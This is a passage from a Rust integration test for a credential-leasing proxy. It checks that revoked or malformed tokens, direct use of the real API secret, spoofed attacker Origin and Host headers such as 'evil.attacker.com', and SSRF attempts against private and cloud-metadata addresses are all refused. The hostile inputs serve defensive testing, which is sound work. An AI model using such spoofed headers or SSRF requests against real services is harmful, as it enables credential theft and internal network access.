    let (_, tok_b3d) = mint_auto_lease_with_id(agent_sock, "thread-slot", "b3d.api").await?;
    let (_, tok_short) = mint_auto_lease_with_id(agent_sock, "thread-slot", "paperget.api").await?;
    let (revoked_id, tok_revoked) =
        mint_auto_lease_with_id(agent_sock, "thread-slot", "hf.api").await?;
    let revoke = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::RevokeLease {
            lease_id: revoked_id,
        },
    )
    .await?;
    assert_eq!(revoke.code, DecisionCode::Ok);

    let hf_url = format!("http://{rev_addr}/hf/v1/models");
    let b3d_url = format!("http://{rev_addr}/b3d/v1/render");

    let res = http
        .get(&hf_url)
        .header("Authorization", format!("Bearer {tok_hf}"))
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::OK);
    let body = res.text().await?;
    let json: serde_json::Value = serde_json::from_str(&body)?;
    assert_eq!(json["bearer_is_real"], true, "{body}");
    assert!(!body.contains(&tok_hf), "{body}");
    assert!(!body.contains(REAL_API_SECRET), "{body}");

    let res = http
        .post(&b3d_url)
        .header("x-api-key", &tok_b3d)
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::OK);
    let body = res.text().await?;
    let json: serde_json::Value = serde_json::from_str(&body)?;
    assert_eq!(json["api_key_is_real"], true, "{body}");
    assert!(!body.contains(&tok_b3d), "{body}");

    let res = http
        .get(&hf_url)
        .header("x-latch-lease", &tok_hf)
        .header("Authorization", "Bearer hf_agent_placeholder")
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::OK);
    let json: serde_json::Value = res.json().await?;
    assert_eq!(json["bearer_is_real"], true);

    let hits_before_denials = echo_state.hits.load(Ordering::SeqCst);

    let paperget_url = format!("http://{rev_addr}/paperget/search");
    tokio::time::sleep(std::time::Duration::from_millis(2100)).await;
    let bogus_256 = URL_SAFE_NO_PAD.encode([0x5au8; 32]);
    let denied: Vec<(&str, &str, String)> = vec![
        (&hf_url, "Authorization", "Bearer not-a-lease".to_owned()),
        (&hf_url, "Authorization", format!("Bearer {bogus_256}")),
        (&hf_url, "Authorization", format!("Bearer {tok_b3d}")),
        (&hf_url, "Authorization", format!("Bearer {tok_revoked}")),
        (&hf_url, "Authorization", format!("Bearer{tok_hf}")),
        (&hf_url, "Authorization", format!("Basic {tok_hf}")),
        (&hf_url, "x-api-key", tok_hf.clone()),
        (&b3d_url, "x-api-key", tok_hf.clone()),
        (&b3d_url, "x-api-key", bogus_256.clone()),
        (&b3d_url, "Authorization", format!("Bearer {tok_b3d}")),
        (
            &paperget_url,
            "Authorization",
            format!("Bearer {tok_short}"),
        ),
    ];
    for (url, header, value) in &denied {
        let res = http.get(*url).header(*header, value).send().await?;
        let status = res.status();
        let body = res.text().await?;
        assert_eq!(status, StatusCode::FORBIDDEN, "{url} {header}: {body}");
        assert!(body.starts_with("latch: "), "{body}");
    }

    let res = http
        .get(&hf_url)
        .header("x-latch-lease", &tok_revoked)
        .header("Authorization", format!("Bearer {tok_hf}"))
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::FORBIDDEN);

    let res = http
        .get(&hf_url)
        .header("Authorization", format!("Bearer {REAL_API_SECRET}"))
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::FORBIDDEN);
    assert!(res.text().await?.contains("exfiltration blocked"));

    let res = http
        .get(&hf_url)
        .header("Authorization", format!("Bearer {tok_hf}"))
        .header("Origin", "https://evil.browser.example")
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::FORBIDDEN);
    let res = http
        .get(&hf_url)
        .header("Authorization", format!("Bearer {tok_hf}"))
        .header("Host", "evil.attacker.com")
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::FORBIDDEN);
    let res = http
        .post(&b3d_url)
        .header("x-api-key", &tok_b3d)
        .header("Host", "evil.attacker.com")
        .send()
        .await?;
    assert_eq!(res.status(), StatusCode::FORBIDDEN);

    assert_eq!(
        echo_state.hits.load(Ordering::SeqCst),
        hits_before_denials,
        "denied requests must never reach the upstream"
    );

    let (_, tok_ok) = mint_auto_lease_with_id(agent_sock, "thread-slot", "sparks.dsgb10").await?;
    let (_, tok_strict) =
        mint_auto_lease_with_id(agent_sock, "thread-slot", "sparks.strict").await?;
    let (_, tok_imds) = mint_auto_lease_with_id(agent_sock, "thread-slot", "sparks.imds").await?;
    let (_, tok_ali) = mint_auto_lease_with_id(agent_sock, "thread-slot", "sparks.alibaba").await?;

    for (prefix, tok, reason) in [
        (
            "sparks-strict",
            &tok_strict,
            "private RFC1918/CGNAT address",
        ),
        ("sparks-imds", &tok_imds, "cloud metadata endpoint"),
        ("sparks-ali", &tok_ali, "cloud metadata endpoint"),
    ] {
        let res = http
            .get(format!("http://{rev_addr}/{prefix}/v1/health"))
            .header("x-latch-lease", tok.as_str())
            .send()
            .await?;
        let status = res.status();
        let body = res.text().await?;
        assert_eq!(status, StatusCode::FORBIDDEN, "{prefix}: {body}");
        assert!(body.contains("SSRF blocked"), "{prefix}: {body}");
        assert!(body.contains(reason), "{prefix}: {body}");
    }

    let private_dial = tokio::time::timeout(
        std::time::Duration::from_millis(1500),
        http.get(format!("http://{rev_addr}/sparks-ok/v1/health"))
            .header("x-latch-lease", &tok_ok)
            .send(),
    )
    .await;
    if let Ok(res) = private_dial {
        let res = res?;
        let status = res.status();
        let body = res.text().await?;
        assert!(!body.contains("SSRF blocked"), "{body}");
        assert_eq!(status, StatusCode::BAD_GATEWAY, "{body}");
    }

    daemon.shutdown().await;
    let _ = echo_stop.send(());
    Ok(())
}
